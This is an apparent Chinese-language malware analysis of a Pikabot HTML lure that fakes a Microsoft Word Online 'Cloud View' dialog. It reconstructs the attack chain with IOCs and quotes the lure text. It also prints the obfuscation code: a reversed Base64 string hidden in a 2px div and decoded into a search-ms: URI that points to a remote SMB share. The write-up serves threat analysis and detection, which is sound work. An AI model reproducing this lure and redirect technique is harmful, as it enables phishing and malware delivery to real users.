# [sample] Pikabot 高仿 Microsoft Word Online 弹窗 HTML 诱骗投递样本（eao4.html · 7543eb88）

* **攻击类型**：Web 仿冒云办公弹窗与协议诱导投递 · 冒充 Microsoft Word Online `Cloud View` 模态框、混搭真实 Chrome 网上应用店外链与 2px 逆序 Base64 `search-ms:` SMB 分享链接重定向
* **活跃时间与地区**：2024-03-27 首次捕获 · 目标地区、受害规模与涉案金额未在原始样本档案中披露
* **涉事软件与样本**：
  * **诱饵样本文件名与体积**：`eao4.html`（HTML 文档，体积 `5,553` 字节）
  * **仿冒品牌与热链合法资源**：`Microsoft Word Online`（`© Microsoft 2024`）；热链 `hxxps://www[.]microsoft[.]com/favicon[.]ico`、维基百科 Word 图标及 `hxxps://code[.]jquery[.]com/jquery-3[.]7[.]1[.]min[.]js`；背景图外链 `hxxps://jasonfnorth[.]com/assets/images/background[.]gif`
  * **恶意家族与情报标签**：`Pikabot-FakeWordOnline-HTML`（MalwareBazaar 标签：`html, Pikabot, ta577, tr`）
  * **信任锚外链（真实扩展页）**：`hxxps://chromewebstore[.]google[.]com/detail/word-online/fiombgjlkfpdpkbhfioofeeinbehmajg?hl=en`
  * **逆序 Base64 解码重定向目标**：`search-ms://query=document_03.26.url&crumb=location:\\170[.]130[.]55[.]130\share&displayname=\\onedrive.live.com`
  * **SHA-256**：`7543eb88a74a54a38602af9426049621bd64460ecb36c6b1cf08d7c221038974`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/Pikabot-FakeWordOnline-HTML_7543eb88a74a_7543eb88a74a54a38602af9426049621bd64460ecb36c6b1cf08d7c221038974.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/Pikabot-FakeWordOnline-HTML_7543eb88a74a54a3.html`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：HTML 附件/落地页投递与微软视觉锚点渲染

* **行为序列与强迫交互**：
  1. 攻击者通过邮件附件或钓鱼链接向受害者投递名为 `eao4.html` 的网页文件。
  2. 受害者在浏览器中打开页面后，`<head>` 立即热链加载微软官方 `favicon.ico`、维基百科 Word 图标及外部背景图 `background.gif`，并由 `$(document).ready()` 调用 `openModal()` 以 1.5 秒淡入动画展示 `Microsoft Word Online` 模态弹窗。
* **真实诱骗原话 / 界面文案**：原文未披露邮件投递阶段具体话术，界面诱骗文案见阶段 2 模态弹窗内容。

#### 阶段 2：真假双按钮信任操纵与弹窗强迫交互

* **行为序列与强迫交互**：
  1. 模态框以“文档无法在线模式显示，请使用云端查看按钮”迫使受害者交互，并在底部标注 `© Microsoft 2024` 伪装官方授权。
  2. 弹窗并排设置两个按钮：次要灰色按钮 `Details` 直接指向真实的 Google Chrome 网上应用店官方 Word Online 扩展页，供起疑用户核验；主蓝色按钮 `Cloud View`（`#download`）则绑定恶意跳转监听。
  3. 若用户点击模态框外部空白区域试图关闭窗口，`window` 点击事件触发 `showError()` 弹出报错警告框，进一步促使其点击主按钮。
* **真实诱骗原话 / 界面文案**：

> **【高仿 Microsoft Word Online 模态弹窗文案（提取自 HTML DOM）】**
> * `"Word Online"`（英语，网页 `<title>`：“Word Online”）
> * `"Create, edit and share Word documents. Work with others on shared projects, in real-time."`（英语，弹窗顶部说明：“创建、编辑和共享 Word 文档。与他人在共享项目中实时协作。”）
> * `"Unable to display this document in online mode, please use the cloud viewing button."`（英语，主提示语：“无法在在线模式下显示此文档，请使用云端查看按钮。”）
> * `"Cloud View"`（英语，主蓝色按钮 `#download`：“云端查看”）
> * `"Details"`（英语，次灰色按钮，指向真实 Chrome 网上应用店 Word Online 页面：“详情”）
> * `"© Microsoft 2024"`（英语，页脚版权声明：“© Microsoft 2024”）
>
> **【点击弹窗外区域触发的警告弹窗】**
> * `"Something went wrong!"`（英语，`alert` 报错弹窗：“出错了！”）

#### 阶段 3：逆序 Base64 解码与 `search-ms:` 协议重定向

* **行为序列与强迫交互**：
  1. 受害者点击蓝色按钮 `Cloud View` 后，脚本读取隐蔽在 `font-size: 2px` 元素 `<div id="uri">` 中的逆序 Base64 字符串，经 `reverse()` 反转再调用 `atob()` 解码后赋值给 `document.location.href`。
  2. 解码得到的 `search-ms:` Windows 搜索协议 URI 将远程主机 `170[.]130[.]55[.]130\share` 伪装为 `displayname=\\onedrive.live.com`，拉起系统文件搜索窗口检索远程 `document_03.26.url`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（跳转在点击按钮后由脚本静默触发）。

#### 阶段 4：远程共享载荷投递与静态分析边界

* **行为序列与强迫交互**：
  1. 若系统放行 `search-ms:` 协议并展示伪装为 OneDrive 的远程文件列表，受害者双击 `document_03.26.url` 后将触发下游加载与 `Pikabot` 植入（依据 MalwareBazaar 情报标签 `Pikabot, ta577` 关联）。
  2. 静态边界说明：本地 `5,553` 字节 `eao4.html` 实样本身不含 `<form>` 或 `<input type="password">` 凭据输入控件，实际恶意载荷位于外部 SMB 共享 `170[.]130[.]55[.]130\share`。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（下游 `document_03.26.url` 及后续载荷未包含在当前单文件样本中）。

---

### 真实样本静态逆向与代码对抗特征

* **2px 极微字体 DOM 隐写与长注释混淆**：
  * 将逆序 Base64 URI 藏于 2px 极微字体 `div#uri`，故意使 `==` 填充符位于字符串开头以规避正向 Base64 规则与 `search-ms://` 关键字匹配；`<script>` 头部插入长随机字母数字块注释做字节干扰。
```html
<div id="uri" style="font-size: 2px;">==QbvNmLlZXas5SZ2lmckVmb...oNmchV2c</div>
<script>
/* 随机字母数字长注释填充 */
function reverse(s){ return s.split("").reverse().join(""); }
// 点击 #download 时读取 #uri 内容反转并 Base64 解码，跳转至：
// search-ms://query=document_03.26.url&crumb=location:\\170[.]130[.]55[.]130\share&displayname=\\onedrive.live.com
</script>
```
* **合法信任锚点混搭结构**：
  * 次按钮外链真实 Google Chrome 网上应用店扩展页（`chromewebstore[.]google[.]com/detail/word-online/fiombgjlkfpdpkbhfioofeeinbehmajg?hl=en`），图标与脚本分别热链 `microsoft[.]com`、维基百科与 `code[.]jquery[.]com`，提升页面视觉与链接可信度。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本案为基于真实落地 HTML 样本的静态逆向分析档案）。
* **真实下载样本**：
  * **来源池与情报标签**：`live_malwarebazaar`（家族分类：`Pikabot-FakeWordOnline-HTML`；原始文件名 `eao4.html`；标签 `html, Pikabot, ta577, tr`）
  * **SHA-256**：`7543eb88a74a54a38602af9426049621bd64460ecb36c6b1cf08d7c221038974`
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/Pikabot-FakeWordOnline-HTML_7543eb88a74a_7543eb88a74a54a38602af9426049621bd64460ecb36c6b1cf08d7c221038974.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/Pikabot-FakeWordOnline-HTML_7543eb88a74a54a3.html`
  * **本地历史归档样本路径**：[7543eb88a74a54a38602af9426049621bd64460ecb36c6b1cf08d7c221038974.html](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/7543eb88a74a54a3/7543eb88a74a54a38602af9426049621bd64460ecb36c6b1cf08d7c221038974.html)
